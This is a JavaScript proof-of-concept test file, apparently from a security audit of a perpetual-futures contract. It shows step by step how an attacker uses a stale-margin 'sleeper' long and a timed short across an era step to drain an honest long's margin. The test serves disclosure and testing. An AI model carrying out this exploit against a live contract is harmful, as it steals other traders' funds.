// PoC 2. Margin is measured against ENTRY notional and a position that is unmatched (or heavily
// diluted) does not mark to the index. Its margin therefore goes stale: after the index has risen
// k-fold while it sat unmatched, it carries 150%/k of current notional, is NOT liquidatable
// (equity is still 150% of entry notional), and can be matched at will. A single-accrual fall of
// more than 150%/k then leaves it under water and the shortfall is charged to the other longs.
//
// mechanism.md section 4 says "a long's [loss] is capped at notional". It is not: the sleeper below
// loses 200% of its entry notional on a 20% step.
//
// Here the same account owns the sleeper long and the short that collects from the long pot, so
// the shortfall it "suffers" on one leg is the profit of the other and the bill lands on the
// honest long. The single-accrual fall is the era step, which nobody can liquidate ahead of.
const { expect } = require("chai");
const {
  MAINNET,
  UNIT,
  DEFAULT_DIFFICULTY,
  deployPerp,
  openAt,
  mine,
  actors,
  free,
  fmt,
  pct,
  blockNumber,
} = require("./pocUtil");

describe("PoC 2: stale entry notional turns the era step into a wipe-out of honest longs", function () {
  it("a 26:1 sleeper long, matched one block before a 20% step, takes 100% of a 150%-margined long's margin", async function () {
    const [victim, attacker, sybil, keeper] = await actors();
    const boundary = (await blockNumber()) + 600n;
    const perp = await deployPerp({ ...MAINNET, eraLength: boundary });

    // 1. The sleeper: a lone long, 26 units, minimum margin, opened while the index is low.
    const sleeper = await openAt(perp, sybil, true, 26n * UNIT);
    const i0 = sleeper.index;

    // 2. Difficulty falls to a tenth; a full window later the index is 10x. The sleeper is
    //    unmatched, so nothing accrues to it and its margin requirement does not move.
    await perp.setDifficulty(DEFAULT_DIFFICULTY / 10n);
    await mine(270);
    await perp.poke();
    const i1 = await perp.getIndex();
    expect(i1).to.equal(i0 * 10n);
    const sleeperView = await perp.previewPosition(sleeper.id);
    expect(sleeperView.equity).to.equal(sleeper.margin);
    expect(sleeperView.liquidatable).to.equal(false);
    // Its margin is 15% of what the same size costs to open now.
    const currentNotional = (26n * UNIT * i1) / UNIT;
    console.log(`      sleeper margin / current notional   ${pct(sleeper.margin, currentNotional)}`);
    await expect(perp.connect(keeper).liquidate(sleeper.id)).to.be.revertedWithCustomError(perp, "NotLiquidatable");

    // 3. An honest long opens 1 unit at the current index with the full 150%.
    const honest = await openAt(perp, victim, true, 1n * UNIT);
    expect(honest.index).to.equal(i1);

    // 4. Last block of the era: the attacker matches both longs with a 27-unit short.
    await mine(boundary - (await blockNumber()) - 1n);
    const short = await openAt(perp, attacker, false, 27n * UNIT);
    expect(BigInt(short.receipt.blockNumber)).to.equal(boundary);
    // Still nothing a keeper can do about the sleeper.
    expect((await perp.previewPosition(sleeper.id)).liquidatable).to.equal(false);

    // 5. First block of the new era: the attacker closes the short.
    await perp.connect(attacker).closePosition(short.id);
    expect(await perp.getIndex()).to.equal((i1 * 4n) / 5n);
    const shortProfit = (await free(perp, attacker)) - short.margin;

    // The sleeper lost 2x its entry notional (the doc says a long's loss is capped at 1x).
    const sleeperEquity = await perp.previewEquity(sleeper.id);
    expect(sleeperEquity).to.be.lt(0n);
    expect(sleeper.margin - sleeperEquity).to.be.closeTo(2n * sleeper.notional, 10n);

    // The honest long's own loss on the step is 20% of its notional: it should hold 130%.
    const honestEquity = await perp.previewEquity(honest.id);
    expect(honestEquity).to.be.closeTo(honest.margin - honest.notional / 5n, 10n);
    // But the long pot is empty: the sleeper's shortfall was paid out of the honest margin.
    const honestView = await perp.previewPosition(honest.id);
    console.log(`      honest long: equity ${fmt(honestView.equity)}  close value ${fmt(honestView.closeValue)}`);
    expect(honestView.closeValue).to.be.lt(10n ** 13n);

    await perp.connect(victim).closePosition(honest.id);
    const honestPaid = await free(perp, victim);
    await perp.connect(sybil).closePosition(sleeper.id);
    const sleeperPaid = await free(perp, sybil);

    const attackerNet = shortProfit - (sleeper.margin - sleeperPaid);
    console.log(
      `      honest long posted ${fmt(honest.margin)}  recovered ${fmt(honestPaid)}  (fair loss was ${fmt(honest.notional / 5n)})`,
    );
    console.log(
      `      attacker: short +${fmt(shortProfit)}  sleeper -${fmt(sleeper.margin - sleeperPaid)}  net +${fmt(attackerNet)}`,
    );

    // The honest long loses everything; the attacker's two legs net exactly that margin.
    expect(honestPaid).to.be.lt(10n ** 13n);
    expect(attackerNet).to.be.closeTo(honest.margin, 10n ** 13n);
    // Of which only 20% of the honest notional was a fair directional loss.
    expect(attackerNet).to.be.gt(7n * (honest.notional / 5n));

    // Accounting is intact throughout: this is a mechanism flaw, not an arithmetic one.
    const m = await perp.getMarket();
    expect(m.longOpenInterest + m.shortOpenInterest).to.equal(0n);
  });
});
